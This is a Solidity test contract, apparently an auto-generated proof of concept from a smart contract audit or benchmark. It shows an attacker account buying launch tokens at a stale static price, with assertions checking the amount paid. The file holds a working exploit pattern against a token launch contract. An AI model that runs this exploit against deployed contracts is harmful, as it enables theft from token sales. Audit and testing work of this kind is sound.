// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_31_L10b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        // Manager creates a launch group whose currency config has a static tokenPriceBps.
        _setupLaunchGroup();

        // Mutation: use a different account type for the key step (user2 instead of user1).
        address attacker = user2;
        _attacker(attacker);
        _measureToken(address(currency));

        uint256 tokenAmount = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: bytes32(uint256(0x1234)),
            userId: bytes32(uint256(0x5678)),
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        uint256 balBefore = currency.balanceOf(attacker);
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
        uint256 balAfter = currency.balanceOf(attacker);

        // The recorded amounts come purely from the stale static bps, not any live market quote.
        ParticipationInfo memory info = launch.getParticipationInfo(req.launchParticipationId);
        assertEq(info.tokenAmount, tokenAmount, "token amount from stale bps");
        uint256 expectedCurrency = _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount);
        assertEq(info.currencyAmount, expectedCurrency, "currency amount from stale bps");

        // Attacker paid exactly the stale-rate currency amount and is entitled to the full tokenAmount.
        assertEq(balBefore - balAfter, expectedCurrency, "attacker paid stale-rate currency");
        assertEq(info.userAddress, attacker, "attacker recorded as participant");
    }
}
